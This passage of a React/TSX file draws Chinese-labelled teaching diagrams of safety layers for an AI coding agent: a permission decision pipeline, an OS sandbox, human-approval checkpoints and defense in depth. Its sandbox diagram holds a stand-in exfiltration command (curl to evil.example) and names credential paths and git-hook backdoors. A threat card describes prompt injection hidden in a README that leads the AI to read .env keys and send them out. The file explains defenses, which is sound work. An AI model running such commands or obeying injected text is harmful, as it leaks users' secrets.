import { useId } from 'react';

const FONT = 'var(--font-sans)';
const MONO = 'var(--font-mono)';

/* ==========================================================================
   9.1 Interactive Permission Decision Pipeline (920 × 390)
   ========================================================================== */
export type PermissionScenarioId = 'read-file' | 'edit-workspace' | 'sensitive-path';

interface PermissionScenarioSpec {
  id: PermissionScenarioId;
  command: string;
  intent: string;
  stopStage: 'allow' | 'ask' | 'deny';
  stageNotes: {
    hook: string;
    deny: string;
    ask: string;
    allow: string;
  };
  outcomeTitle: string;
  outcomeDetail: string;
  outcomeTone: 'success' | 'warning' | 'danger';
}

const PERMISSION_SCENARIOS: Record<PermissionScenarioId, PermissionScenarioSpec> = {
  'read-file': {
    id: 'read-file',
    command: 'Read("src/auth/session.ts")',
    intent: '只读查看项目源码',
    stopStage: 'allow',
    stageNotes: {
      hook: '参数合规，检查通过',
      deny: '不是禁止项，放行',
      ask: '只读操作无需打扰用户',
      allow: '命中只读允许规则',
    },
    outcomeTitle: '自动放行，直接读取文件',
    outcomeDetail: '低风险只读操作不弹窗，既流畅又避免用户点到麻木',
    outcomeTone: 'success',
  },
  'edit-workspace': {
    id: 'edit-workspace',
    command: 'Bash("npm test && git status")',
    intent: '在终端执行测试命令',
    stopStage: 'ask',
    stageNotes: {
      hook: '参数合规，检查通过',
      deny: '不是禁止项，放行',
      ask: '执行终端命令需人工确认',
      allow: '暂缓，等用户点头后再跑',
    },
    outcomeTitle: '暂停执行，弹窗请用户确认',
    outcomeDetail: '把完整命令展示给用户，可选择“仅本次允许”或“本次会话允许”',
    outcomeTone: 'warning',
  },
  'sensitive-path': {
    id: 'sensitive-path',
    command: 'Write(".git/hooks/pre-commit")',
    intent: '修改 Git 钩子等高危配置',
    stopStage: 'deny',
    stageNotes: {
      hook: '识别到敏感路径写入',
      deny: '触发硬边界，直接拦截',
      ask: '已拦截，不再往下走',
      allow: '已拦截，绝不静默放行',
    },
    outcomeTitle: '立即拒绝（默认保守 Fail-Closed）',
    outcomeDetail: '拒绝规则与敏感路径保护排在最前面，即使宽松模式也不能绕过',
    outcomeTone: 'danger',
  },
};

export function PermissionPipelineSvg({ scenario }: { scenario: PermissionScenarioId }) {
  const uid = useId().replace(/:/g, '');
  const spec = PERMISSION_SCENARIOS[scenario];

  const accent = 'var(--color-accent)';
  const accentSoft = 'var(--color-accent-soft)';
  const ok = 'var(--color-success)';
  const okSoft = 'var(--color-success-soft)';
  const warn = 'var(--color-warning)';
  const warnSoft = 'var(--color-warning-soft)';
  const danger = 'var(--color-danger)';
  const dangerSoft = 'var(--color-danger-soft)';
  const muted = 'var(--color-text-muted)';

  const arrId = `p04-perm-arr-${uid}`;
  const arrHiId = `p04-perm-hi-${uid}`;

  const stages = [
    {
      key: 'hook',
      x: 24,
      w: 196,
      step: '第 1 关 · 启动前钩子',
      title: 'PreToolUse 钩子检查',
      sub: '可直接拦截；放行仍须过后续关',
      note: spec.stageNotes.hook,
      state: 'passed' as 'passed' | 'stopped' | 'skipped',
      tone: 'accent' as 'accent' | 'danger' | 'warning' | 'success',
    },
    {
      key: 'deny',
      x: 248,
      w: 196,
      step: '第 2 关 · 最高优先级',
      title: '一票否决与敏感红线',
      sub: 'Deny 规则 / .git / ~/.ssh',
      note: spec.stageNotes.deny,
      state: spec.stopStage === 'deny' ? ('stopped' as const) : ('passed' as const),
      tone: 'danger' as const,
    },
    {
      key: 'ask',
      x: 472,
      w: 196,
      step: '第 3 关 · 停下来问人',
      title: '人工确认规则',
      sub: 'Ask 规则 / 越界动作弹窗',
      note: spec.stageNotes.ask,
      state:
        spec.stopStage === 'deny'
          ? ('skipped' as const)
          : spec.stopStage === 'ask'
            ? ('stopped' as const)
            : ('passed' as const),
      tone: 'warning' as const,
    },
    {
      key: 'allow',
      x: 696,
      w: 200,
      step: '第 4 关 · 最终出口',
      title: 'Allow 放行或兜底',
      sub: '未命中则询问（无头模式拒）',
      note: spec.stageNotes.allow,
      state: spec.stopStage === 'allow' ? ('stopped' as const) : ('skipped' as const),
      tone: 'success' as const,
    },
  ];

  const toneColor = (t: 'accent' | 'danger' | 'warning' | 'success') =>
    t === 'danger' ? danger : t === 'warning' ? warn : t === 'success' ? ok : accent;
  const toneSoft = (t: 'accent' | 'danger' | 'warning' | 'success') =>
    t === 'danger' ? dangerSoft : t === 'warning' ? warnSoft : t === 'success' ? okSoft : accentSoft;

  const outcomeColor =
    spec.outcomeTone === 'danger' ? danger : spec.outcomeTone === 'warning' ? warn : ok;
  const outcomeSoft =
    spec.outcomeTone === 'danger' ? dangerSoft : spec.outcomeTone === 'warning' ? warnSoft : okSoft;

  return (
    <svg
      viewBox="0 0 920 390"
      className="h-auto w-full select-none"
      role="img"
      aria-label="权限裁决流水线图解：展示一次工具调用依次经过前置校验、一票否决红线、人工确认规则和最终放行出口的完整流程"
    >
      <defs>
        <marker
          id={arrId}
          viewBox="0 0 10 10"
          refX="8"
          refY="5"
          markerWidth="5.5"
          markerHeight="5.5"
          orient="auto-start-reverse"
        >
          <path d="M 1 1 L 9 5 L 1 9 z" fill={muted} />
        </marker>
        <marker
          id={arrHiId}
          viewBox="0 0 10 10"
          refX="8"
          refY="5"
          markerWidth="5.5"
          markerHeight="5.5"
          orient="auto-start-reverse"
        >
          <path d="M 1 1 L 9 5 L 1 9 z" fill={outcomeColor} />
        </marker>
      </defs>

      {/* Top Incoming Tool Call Banner */}
      <rect x="24" y="14" width="872" height="58" rx="14" fill="var(--color-bg-nested)" />
      <rect x="38" y="29" width="96" height="26" rx="13" fill={accentSoft} />
      <text x="86" y="46" textAnchor="middle" fill={accent} fontSize="10.2" fontWeight="800" fontFamily={FONT}>
        模型请求调用
      </text>
      <text x="148" y="46" fill="var(--color-text-primary)" fontSize="12.2" fontWeight="700" fontFamily={MONO}>
        {spec.command}
      </text>
      <text x="880" y="46" textAnchor="end" fill="var(--color-text-secondary)" fontSize="10.5" fontWeight="600" fontFamily={FONT}>
        场景：{spec.intent}
      </text>

      {/* Main Deterministic Precedence Pipeline */}
      {stages.map((s, i) => {
        const isStopped = s.state === 'stopped';
        const isSkipped = s.state === 'skipped';
        const c = toneColor(s.tone);
        const soft = toneSoft(s.tone);
        const cardFill = isStopped ? soft : 'var(--color-bg-nested)';
        const activeArrow =
          i === 0 ||
          (i === 1 && spec.stopStage !== 'deny') ||
          (i === 2 && spec.stopStage === 'allow');

        return (
          <g key={s.key} opacity={isSkipped ? 0.45 : 1}>
            <rect
              x={s.x}
              y="98"
              width={s.w}
              height="146"
              rx="14"
              fill={cardFill}
              stroke={isStopped ? c : 'none'}
              strokeWidth="1.5"
            />
            <rect x={s.x + 12} y="112" width={s.w - 24} height="22" rx="11" fill={isStopped ? 'var(--color-bg-nested)' : soft} />
            <text
              x={s.x + s.w / 2}
              y="126.5"
              textAnchor="middle"
              fill={c}
              fontSize="9.4"
              fontWeight="800"
              fontFamily={FONT}
            >
              {s.step}
            </text>

            <text
              x={s.x + 14}
              y="157"
              fill="var(--color-text-primary)"
              fontSize="11.4"
              fontWeight="800"
              fontFamily={FONT}
            >
              {s.title}
            </text>
            <text
              x={s.x + 14}
              y="176"
              fill="var(--color-text-muted)"
              fontSize="9.4"
              fontFamily={FONT}
            >
              {s.sub}
            </text>

            <line
              x1={s.x + 14}
              y1="192"
              x2={s.x + s.w - 14}
              y2="192"
              stroke="var(--color-border-subtle)"
              strokeWidth="1"
            />

            <text
              x={s.x + 14}
              y="214"
              fill={isStopped ? c : 'var(--color-text-secondary)'}
              fontSize="9.8"
              fontWeight={isStopped ? '700' : '500'}
              fontFamily={FONT}
            >
              {s.note}
            </text>

            {i < stages.length - 1 && (
              <line
                x1={s.x + s.w + 2}
                y1="171"
                x2={stages[i + 1].x - 6}
                y2="171"
                stroke={activeArrow ? outcomeColor : muted}
                strokeWidth={activeArrow ? '2' : '1.4'}
                strokeDasharray={activeArrow ? undefined : '4 3'}
                markerEnd={`url(#${activeArrow ? arrHiId : arrId})`}
              />
            )}
          </g>
        );
      })}

      {/* Final Decision Banner */}
      <rect x="24" y="268" width="872" height="58" rx="14" fill={outcomeSoft} />
      <rect x="38" y="284" width="12" height="26" rx="6" fill={outcomeColor} />
      <text x="64" y="294" fill={outcomeColor} fontSize="11.6" fontWeight="800" fontFamily={FONT}>
        结果：{spec.outcomeTitle}
      </text>
      <text x="64" y="314" fill="var(--color-text-primary)" fontSize="10.4" fontFamily={FONT}>
        {spec.outcomeDetail}
      </text>

      {/* Bottom Rule Priority Footnote */}
      <rect x="24" y="340" width="872" height="36" rx="10" fill="var(--color-bg-nested)" />
      <text x="460" y="362" textAnchor="middle" fill="var(--color-text-secondary)" fontSize="10.2" fontWeight="600" fontFamily={FONT}>
        配置覆盖顺序：组织托管 ＞ 命令行参数 ＞ 项目本地 ＞ 仓库共享 ＞ 全局个人；各层规则合并后始终按 Deny ＞ Ask ＞ Allow 裁决
      </text>
    </svg>
  );
}

/* ==========================================================================
   9.2 OS Sandbox Boundary Cross-Section (920 × 396)
   ========================================================================== */
export type SandboxViewMode = 'unsandboxed' | 'sandboxed';

export function SandboxIsolationSvg({ mode }: { mode: SandboxViewMode }) {
  const uid = useId().replace(/:/g, '');
  const isSandboxed = mode === 'sandboxed';

  const ok = 'var(--color-success)';
  const okSoft = 'var(--color-success-soft)';
  const warn = 'var(--color-warning)';
  const warnSoft = 'var(--color-warning-soft)';
  const danger = 'var(--color-danger)';
  const dangerSoft = 'var(--color-danger-soft)';
  const accent = 'var(--color-accent)';
  const accentSoft = 'var(--color-accent-soft)';
  const dsh = 'var(--color-brand-deepseek)';
  const dshSoft = 'var(--color-brand-deepseek-soft)';

  const arrBad = `p04-sb-bad-${uid}`;

  return (
    <svg
      viewBox="0 0 920 396"
      className="h-auto w-full select-none"
      role="img"
      aria-label="操作系统级沙箱隔离剖面图：对比无沙箱与开启 OS 沙箱后，命令及其子进程在工作区、敏感目录与外网上的不同访问边界"
    >
      <defs>
        <marker id={arrBad} viewBox="0 0 10 10" refX="8" refY="5" markerWidth="5.5" markerHeight="5.5" orient="auto-start-reverse">
          <path d="M 1 1 L 9 5 L 1 9 z" fill={danger} />
        </marker>
      </defs>

      {/* Top Mode Banner */}
      <rect x="20" y="12" width="880" height="38" rx="11" fill={isSandboxed ? okSoft : dangerSoft} />
      <text
        x="460"
        y="35"
        textAnchor="middle"
        fill={isSandboxed ? ok : danger}
        fontSize="11.2"
        fontWeight="800"
        fontFamily={FONT}
      >
        {isSandboxed
          ? '开启 OS 沙箱后：哪怕放行了脚本，操作系统内核也会把它死死关在当前项目里，越界写入与外连直接被拦'
          : '无沙箱时（仅靠文字白名单）：只要放行了 python 或 npm，脚本内部照样可以越界改系统文件或把密钥发往外网'}
      </text>

      {/* Left Zone: Allowed Workspace Container */}
      <rect
        x="20"
        y="66"
        width="370"
        height="262"
        rx="18"
        fill="var(--color-bg-nested)"
        stroke={isSandboxed ? ok : warn}
        strokeWidth={isSandboxed ? '1.8' : '1.2'}
        strokeDasharray={isSandboxed ? undefined : '6 4'}
      />
      <rect x="36" y="80" width="142" height="24" rx="12" fill={isSandboxed ? okSoft : warnSoft} />
      <text
        x="107"
        y="95.5"
        textAnchor="middle"
        fill={isSandboxed ? ok : warn}
        fontSize="10.2"
        fontWeight="800"
        fontFamily={FONT}
      >
        {isSandboxed ? '隔离房间（项目区）' : '无边界宿主机运行'}
      </text>
      <text x="188" y="96" fill="var(--color-text-secondary)" fontSize="10.2" fontWeight="600" fontFamily={FONT}>
        当前工作目录
      </text>

      {/* Agent Process Box */}
      <rect x="36" y="118" width="338" height="62" rx="12" fill="var(--color-bg-surface)" />
      <text x="52" y="141" fill="var(--color-text-primary)" fontSize="11.2" fontWeight="800" fontFamily={FONT}>
        看似无害的命令及其启动的子进程
      </text>
      <text x="52" y="162" fill="var(--color-text-secondary)" fontSize="9.8" fontFamily={MONO}>
        python run_test.py  /  npm test
      </text>

      {/* Inside Workspace Writable Targets */}
      <rect x="36" y="196" width="162" height="54" rx="11" fill={okSoft} />
      <text x="50" y="218" fill={ok} fontSize="10.4" fontWeight="800" fontFamily={FONT}>
        项目源码（可读写）
      </text>
      <text x="50" y="236" fill="var(--color-text-secondary)" fontSize="9.4" fontFamily={MONO}>
        ./src/**  ./tests/**
      </text>

      <rect x="212" y="196" width="162" height="54" rx="11" fill={okSoft} />
      <text x="226" y="218" fill={ok} fontSize="10.4" fontWeight="800" fontFamily={FONT}>
        临时目录（可读写）
      </text>
      <text x="226" y="236" fill="var(--color-text-secondary)" fontSize="9.4" fontFamily={MONO}>
        /tmp/sandbox-*
      </text>

      {/* Protected path inside workspace */}
      <rect x="36" y="264" width="338" height="48" rx="11" fill={isSandboxed ? dshSoft : dangerSoft} />
      <text
        x="50"
        y="285"
        fill={isSandboxed ? dsh : danger}
        fontSize="10.2"
        fontWeight="800"
        fontFamily={FONT}
      >
        项目内的敏感目录：.git/ 与配置文件
      </text>
      <text x="50" y="302" fill="var(--color-text-secondary)" fontSize="9.4" fontFamily={FONT}>
        {isSandboxed
          ? '默认保护为只读或需确认，防止脚本改写 Git 钩子埋后门'
          : '风险：脚本可直接修改 .git/hooks，下次提交代码时自动触发恶意指令'}
      </text>

      {/* Center Wall: Kernel Isolation Barrier */}
      <rect
        x="414"
        y="66"
        width="136"
        height="262"
        rx="16"
        fill={isSandboxed ? accentSoft : 'var(--color-bg-surface)'}
        stroke={isSandboxed ? accent : 'var(--color-border-strong)'}
        strokeWidth={isSandboxed ? '1.8' : '1'}
        strokeDasharray={isSandboxed ? undefined : '5 5'}
      />
      <text
        x="482"
        y="98"
        textAnchor="middle"
        fill={isSandboxed ? accent : 'var(--color-text-muted)'}
        fontSize="11.2"
        fontWeight="800"
        fontFamily={FONT}
      >
        {isSandboxed ? '操作系统隔离墙' : '没有内核边界'}
      </text>
      <text
        x="482"
        y="118"
        textAnchor="middle"
        fill="var(--color-text-secondary)"
        fontSize="9.3"
        fontFamily={FONT}
      >
        {isSandboxed ? '内核强制执行' : '只查过命令字面'}
      </text>

      {/* OS Primitives Pills inside Center Wall */}
      {[
        { y: 140, title: 'macOS', sub: 'Seatbelt 沙箱' },
        { y: 194, title: 'Linux / WSL2', sub: 'bwrap / Landlock / seccomp' },
        { y: 248, title: '出站网络', sub: '禁网或域名代理' },
      ].map((p) => (
        <g key={p.title} opacity={isSandboxed ? 1 : 0.45}>
          <rect x="420" y={p.y} width="124" height="44" rx="10" fill="var(--color-bg-nested)" />
          <text x="482" y={p.y + 18} textAnchor="middle" fill="var(--color-text-primary)" fontSize="9.6" fontWeight="800" fontFamily={FONT}>
            {p.title}
          </text>
          <text x="482" y={p.y + 34} textAnchor="middle" fill="var(--color-text-muted)" fontSize="8.3" fontFamily={FONT}>
            {p.sub}
          </text>
        </g>
      ))}

      {/* Right Zone: Host Sensitive Resources & External Network */}
      <rect x="574" y="66" width="326" height="262" rx="18" fill="var(--color-bg-nested)" />
      <rect x="590" y="80" width="136" height="24" rx="12" fill={dangerSoft} />
      <text x="658" y="95.5" textAnchor="middle" fill={danger} fontSize="10.2" fontWeight="800" fontFamily={FONT}>
        电脑敏感区与外部网络
      </text>

      {[
        {
          y: 118,
          title: '个人私钥与云凭证',
          path: '~/.ssh/  ~/.aws/  ~/.npmrc',
          blockedText: '写入已被拦截；读取需另配 Deny 规则',
          blockedTone: 'warn' as const,
          exposedText: '脚本可直接读取或覆盖你的个人密钥',
        },
        {
          y: 188,
          title: '终端启动脚本与系统配置',
          path: '~/.zshrc  ~/.bashrc  /etc/*',
          blockedText: '内核直接拒写（如 EACCES / EROFS / EPERM）',
          blockedTone: 'ok' as const,
          exposedText: '脚本可往启动文件写入后门长期潜伏',
        },
        {
          y: 258,
          title: '未授权外部网址',
          path: 'curl https://evil.example/upload',
          blockedText: '默认禁网，或本地代理拒绝非白名单域名',
          blockedTone: 'ok' as const,
          exposedText: '脚本把代码和环境变量静默发给攻击者',
        },
      ].map((item) => (
        <g key={item.title}>
          <rect
            x="590"
            y={item.y}
            width="294"
            height="58"
            rx="11"
            fill={isSandboxed ? 'var(--color-bg-surface)' : dangerSoft}
          />
          <text x="604" y={item.y + 19} fill="var(--color-text-primary)" fontSize="10.4" fontWeight="800" fontFamily={FONT}>
            {item.title}
          </text>
          <text x="872" y={item.y + 19} textAnchor="end" fill="var(--color-text-muted)" fontSize="8.8" fontFamily={MONO}>
            {item.path}
          </text>
          <text
            x="604"
            y={item.y + 42}
            fill={isSandboxed ? (item.blockedTone === 'warn' ? warn : ok) : danger}
            fontSize="9.3"
            fontWeight="700"
            fontFamily={FONT}
          >
            {isSandboxed
              ? `${item.blockedTone === 'warn' ? '注意：' : '已拦住：'}${item.blockedText}`
              : `直接暴露：${item.exposedText}`}
          </text>
        </g>
      ))}

      {/* Arrows across the center wall */}
      {[148, 218, 286].map((yPos) =>
        isSandboxed ? (
          <g key={yPos}>
            <line x1="390" y1={yPos} x2="412" y2={yPos} stroke={danger} strokeWidth="2" />
            <circle cx="414" cy={yPos} r="7" fill={danger} />
            <text x="414" y={yPos + 3.2} textAnchor="middle" fill="#ffffff" fontSize="9.5" fontWeight="800" fontFamily={FONT}>
              ×
            </text>
          </g>
        ) : (
          <line
            key={yPos}
            x1="390"
            y1={yPos}
            x2="582"
            y2={yPos}
            stroke={danger}
            strokeWidth="1.8"
            strokeDasharray="5 3"
            markerEnd={`url(#${arrBad})`}
          />
        ),
      )}

      {/* Bottom Scope Clarification */}
      <rect x="20" y="344" width="880" height="38" rx="10" fill="var(--color-bg-nested)" />
      <text x="460" y="367" textAnchor="middle" fill="var(--color-text-secondary)" fontSize="10.2" fontWeight="600" fontFamily={FONT}>
        记住一句分工：权限审批管“能不能启动命令”，OS 沙箱管“就算启动了，它物理上最多能碰到哪些文件和网络”
      </text>
    </svg>
  );
}

/* ==========================================================================
   9.3 HITL Checkpoint Suspend & Resume Timeline (920 × 396)
   ========================================================================== */
export type HitlViewMode = 'safe' | 'pitfall';

export function HitlLifecycleSvg({ mode }: { mode: HitlViewMode }) {
  const uid = useId().replace(/:/g, '');
  const isSafe = mode === 'safe';

  const ok = 'var(--color-success)';
  const okSoft = 'var(--color-success-soft)';
  const warn = 'var(--color-warning)';
  const warnSoft = 'var(--color-warning-soft)';
  const danger = 'var(--color-danger)';
  const dangerSoft = 'var(--color-danger-soft)';
  const dsh = 'var(--color-brand-deepseek)';
  const dshSoft = 'var(--color-brand-deepseek-soft)';
  const muted = 'var(--color-text-muted)';

  const arrBlue = `p04-hitl-b-${uid}`;
  const arrOk = `p04-hitl-ok-${uid}`;
  const arrWarn = `p04-hitl-w-${uid}`;

  return (
    <svg
      viewBox="0 0 920 396"
      className="h-auto w-full select-none"
      role="img"
      aria-label="人工审批存档与读档恢复时序图：以财务退款审批为例，展示节点遇到 interrupt() 后存盘并释放内存，待审批人第二天同意后读档重跑节点的过程"
    >
      <defs>
        <marker id={arrBlue} viewBox="0 0 10 10" refX="8" refY="5" markerWidth="5.5" markerHeight="5.5" orient="auto-start-reverse">
          <path d="M 1 1 L 9 5 L 1 9 z" fill={dsh} />
        </marker>
        <marker id={arrOk} viewBox="0 0 10 10" refX="8" refY="5" markerWidth="5.5" markerHeight="5.5" orient="auto-start-reverse">
          <path d="M 1 1 L 9 5 L 1 9 z" fill={ok} />
        </marker>
        <marker id={arrWarn} viewBox="0 0 10 10" refX="8" refY="5" markerWidth="5.5" markerHeight="5.5" orient="auto-start-reverse">
          <path d="M 1 1 L 9 5 L 1 9 z" fill={warn} />
        </marker>
      </defs>

      {/* Top Mode Banner */}
      <rect x="20" y="12" width="880" height="38" rx="11" fill={isSafe ? okSoft : dangerSoft} />
      <text
        x="460"
        y="35"
        textAnchor="middle"
        fill={isSafe ? ok : danger}
        fontSize="11.2"
        fontWeight="800"
        fontFamily={FONT}
      >
        {isSafe
          ? '正确写法：先发起审批中断，等经理批准后再执行打款——读档重跑时钱只退一次'
          : '常见踩坑：把打款代码误写在 interrupt() 之前——第二天读档从步骤开头重跑，导致重复打款两次！'}
      </text>

      {/* 3 Horizontal Swimlane Backgrounds */}
      {[
        { y: 66, h: 90, label: 'Agent 运行时', sub: '执行步骤代码', tagBg: dshSoft, tagFg: dsh },
        { y: 170, h: 80, label: '存档数据库', sub: 'Checkpointer', tagBg: warnSoft, tagFg: warn },
        { y: 264, h: 74, label: '审批人手机/网页', sub: '人工确认界面', tagBg: okSoft, tagFg: ok },
      ].map((lane) => (
        <g key={lane.label}>
          <rect x="20" y={lane.y} width="880" height={lane.h} rx="14" fill="var(--color-bg-nested)" />
          <rect x="34" y={lane.y + 14} width="108" height="24" rx="12" fill={lane.tagBg} />
          <text x="88" y={lane.y + 30} textAnchor="middle" fill={lane.tagFg} fontSize="10" fontWeight="800" fontFamily={FONT}>
            {lane.label}
          </text>
          <text x="88" y={lane.y + 54} textAnchor="middle" fill="var(--color-text-muted)" fontSize="9" fontFamily={FONT}>
            {lane.sub}
          </text>
        </g>
      ))}

      {/* Step 1: First Run -> Hit interrupt() */}
      <rect
        x="156"
        y="78"
        width="222"
        height="66"
        rx="12"
        fill={isSafe ? 'var(--color-bg-surface)' : dangerSoft}
        stroke={isSafe ? 'none' : danger}
        strokeWidth="1.2"
      />
      <text x="170" y="98" fill={isSafe ? dsh : danger} fontSize="9.2" fontWeight="800" fontFamily={FONT}>
        今天 18:00 · 第 1 趟执行
      </text>
      <text x="170" y="116" fill="var(--color-text-primary)" fontSize="10.2" fontWeight="700" fontFamily={FONT}>
        {isSafe ? '1. 准备退款单摘要 → interrupt()' : '1. 先打款(第1次) → interrupt()'}
      </text>
      <text x="170" y="133" fill="var(--color-text-secondary)" fontSize="9.2" fontFamily={FONT}>
        暂停步骤，把待审内容交出去
      </text>

      {/* Down arrow: Runtime -> Checkpointer */}
      <line x1="266" y1="144" x2="266" y2="178" stroke={warn} strokeWidth="1.8" markerEnd={`url(#${arrWarn})`} />

      {/* Step 2: Checkpointer Persist & Release Memory */}
      <rect x="156" y="184" width="236" height="52" rx="11" fill={warnSoft} />
      <text x="170" y="205" fill={warn} fontSize="10.2" fontWeight="800" fontFamily={FONT}>
        2. 存进数据库（记下 thread_id）
      </text>
      <text x="170" y="223" fill="var(--color-text-secondary)" fontSize="9.2" fontFamily={FONT}>
        完整进度落盘，服务器释放内存下班
      </text>

      {/* Idle Gap in Runtime */}
      <rect
        x="398"
        y="86"
        width="170"
        height="50"
        rx="11"
        fill="var(--color-bg-surface)"
        stroke="var(--color-border-strong)"
        strokeWidth="1"
        strokeDasharray="4 4"
      />
      <text x="483" y="108" textAnchor="middle" fill="var(--color-text-muted)" fontSize="10" fontWeight="700" fontFamily={FONT}>
        服务器零内存等待
      </text>
      <text x="483" y="125" textAnchor="middle" fill="var(--color-text-muted)" fontSize="9" fontFamily={FONT}>
        过夜 / 重启 / 发版都不丢进度
      </text>

      {/* Down arrow to Human */}
      <line x1="392" y1="210" x2="430" y2="274" stroke={ok} strokeWidth="1.6" strokeDasharray="4 3" markerEnd={`url(#${arrOk})`} />

      {/* Step 3: Human Reviews & Approves */}
      <rect x="424" y="276" width="224" height="50" rx="11" fill={okSoft} />
      <text x="438" y="297" fill={ok} fontSize="10.2" fontWeight="800" fontFamily={FONT}>
        3. 第二天 09:30 经理点击“同意”
      </text>
      <text x="438" y="315" fill="var(--color-text-secondary)" fontSize="9.2" fontFamily={MONO}>
        Command(resume=&#123; approved: true &#125;)
      </text>

      {/* Up arrow: Human -> Checkpointer -> Runtime */}
      <line x1="648" y1="296" x2="684" y2="238" stroke={ok} strokeWidth="1.8" markerEnd={`url(#${arrOk})`} />

      <rect x="652" y="184" width="228" height="52" rx="11" fill="var(--color-bg-surface)" />
      <text x="666" y="205" fill="var(--color-text-primary)" fontSize="10.2" fontWeight="800" fontFamily={FONT}>
        4. 按原 thread_id 读回存档
      </text>
      <text x="666" y="223" fill="var(--color-text-secondary)" fontSize="9.2" fontFamily={FONT}>
        还原上下文，并把“同意”送进中断点
      </text>

      <line x1="766" y1="184" x2="766" y2="150" stroke={dsh} strokeWidth="1.8" markerEnd={`url(#${arrBlue})`} />

      {/* Step 4: Second Run (Resume from top of node) */}
      <rect
        x="588"
        y="78"
        width="292"
        height="66"
        rx="12"
        fill={isSafe ? okSoft : dangerSoft}
        stroke={isSafe ? ok : danger}
        strokeWidth="1.4"
      />
      <text x="602" y="98" fill={isSafe ? ok : danger} fontSize="9.2" fontWeight="800" fontFamily={FONT}>
        第二天 09:30 · 仅重跑当前节点（不重跑前序步骤）
      </text>
      <text x="602" y="116" fill="var(--color-text-primary)" fontSize="10.2" fontWeight="700" fontFamily={FONT}>
        {isSafe ? 'interrupt() 返回同意 → 执行打款(仅1次)' : '先打款(第2次重复!) → interrupt() 返回同意'}
      </text>
      <text x="602" y="133" fill="var(--color-text-secondary)" fontSize="9.2" fontFamily={FONT}>
        {isSafe ? '安全完成退款，不会多扣一分钱' : '事故：非幂等操作在重跑节点时被执行了两遍'}
      </text>

      {/* Bottom Note */}
      <rect x="20" y="350" width="880" height="34" rx="10" fill="var(--color-bg-nested)" />
      <text x="460" y="371" textAnchor="middle" fill={muted} fontSize="10" fontWeight="600" fontFamily={FONT}>
        本机终端工具（Claude Code / Codex）只需短暂弹窗等待；线上异步审批（LangGraph 等）必须靠“存档 + 读档”跨天续跑
      </text>
    </svg>
  );
}

/* ==========================================================================
   9.4 Defense-in-Depth Layers & Attack Interception Matrix (920 × 388)
   ========================================================================== */
export function DefenseInDepthSvg() {
  const uid = useId().replace(/:/g, '');
  const accent = 'var(--color-accent)';
  const accentSoft = 'var(--color-accent-soft)';
  const ok = 'var(--color-success)';
  const okSoft = 'var(--color-success-soft)';
  const warn = 'var(--color-warning)';
  const warnSoft = 'var(--color-warning-soft)';
  const danger = 'var(--color-danger)';
  const dangerSoft = 'var(--color-danger-soft)';
  const dsh = 'var(--color-brand-deepseek)';
  const dshSoft = 'var(--color-brand-deepseek-soft)';
  const muted = 'var(--color-text-muted)';

  const arrMuted = `p04-did-arr-${uid}`;

  const layers = [
    {
      num: 'L1',
      title: '进门信任准入',
      desc: '陌生目录确认前禁用 Hook 与扩展',
      color: accent,
      soft: accentSoft,
    },
    {
      num: 'L2',
      title: '最小权限与审批',
      desc: '拒绝优先、敏感路径硬锁、高危问人',
      color: warn,
      soft: warnSoft,
    },
    {
      num: 'L3',
      title: 'OS 沙箱与禁网',
      desc: '锁死项目区写入，默认禁网或限域名',
      color: dsh,
      soft: dshSoft,
    },
    {
      num: 'L4',
      title: '凭据隔离与脱敏',
      desc: '密钥不进上下文，报错脱敏且留痕',
      color: ok,
      soft: okSoft,
    },
  ];

  const threats = [
    {
      y: 162,
      tag: '场景 01',
      title: '刚克隆一个陌生开源项目就中招',
      vector: '项目自带恶意 Hook 或试图篡改 .git/hooks',
      blockedAt: 'L1 + L2 拦住',
      detail: '首次进入陌生目录先确认信任，确认前不加载仓库脚本；.git/ 写操作被红线挡下',
      toneColor: accent,
      toneSoft: accentSoft,
    },
    {
      y: 236,
      tag: '场景 02',
      title: '白名单命令被拼接或脚本越界',
      vector: '利用环境变量、管道或测试脚本修改系统配置',
      blockedAt: 'L2 + L3 拦住',
      detail: '危险环境变量不自动放行；即便脚本启动，OS 沙箱也在内核层拒绝越界写入',
      toneColor: dsh,
      toneSoft: dshSoft,
    },
    {
      y: 310,
      tag: '场景 03',
      title: '读 README / 网页遭间接提示注入',
      vector: '隐藏恶意文字诱导 AI 读 .env 密钥并外发',
      blockedAt: 'L3 + L4 拦住',
      detail: '密钥由运行时隔离不入上下文且日志脱敏；默认禁网或域名白名单直接切断外发',
      toneColor: ok,
      toneSoft: okSoft,
    },
  ];

  return (
    <svg
      viewBox="0 0 920 388"
      className="h-auto w-full select-none"
      role="img"
      aria-label="纵深防御四道防线与三类常见风险拦截图：展示信任准入、最小权限、OS 沙箱与凭据隔离如何层层兜底"
    >
      <defs>
        <marker id={arrMuted} viewBox="0 0 10 10" refX="8" refY="5" markerWidth="5.5" markerHeight="5.5" orient="auto-start-reverse">
          <path d="M 1 1 L 9 5 L 1 9 z" fill={muted} />
        </marker>
      </defs>

      {/* Top Principle Banner */}
      <rect x="20" y="12" width="880" height="36" rx="11" fill={dangerSoft} />
      <text x="460" y="34" textAnchor="middle" fill={danger} fontSize="11.2" fontWeight="800" fontFamily={FONT}>
        纵深防御底线：假设大模型某天会被外部文本带偏，靠模型之外的四道确定性保险层层兜底
      </text>

      {/* 4 Defense Layers Bar */}
      {layers.map((l, idx) => {
        const x = 20 + idx * 224;
        return (
          <g key={l.num}>
            <rect x={x} y="62" width="208" height="74" rx="14" fill="var(--color-bg-nested)" />
            <rect x={x + 12} y="74" width="34" height="20" rx="10" fill={l.soft} />
            <text x={x + 29} y="87.5" textAnchor="middle" fill={l.color} fontSize="9.5" fontWeight="800" fontFamily={MONO}>
              {l.num}
            </text>
            <text x={x + 54} y="88" fill="var(--color-text-primary)" fontSize="10.8" fontWeight="800" fontFamily={FONT}>
              {l.title}
            </text>
            <text x={x + 12} y="114" fill="var(--color-text-secondary)" fontSize="9.3" fontFamily={FONT}>
              {l.desc}
            </text>
          </g>
        );
      })}

      {/* 3 Attack Interception Rows */}
      {threats.map((t) => (
        <g key={t.tag}>
          {/* Left: Threat Card */}
          <rect x="20" y={t.y} width="320" height="62" rx="13" fill="var(--color-bg-nested)" />
          <rect x="32" y={t.y + 11} width="52" height="19" rx="9.5" fill={dangerSoft} />
          <text x="58" y={t.y + 24} textAnchor="middle" fill={danger} fontSize="9" fontWeight="800" fontFamily={FONT}>
            {t.tag}
          </text>
          <text x="92" y={t.y + 24.5} fill="var(--color-text-primary)" fontSize="10.8" fontWeight="800" fontFamily={FONT}>
            {t.title}
          </text>
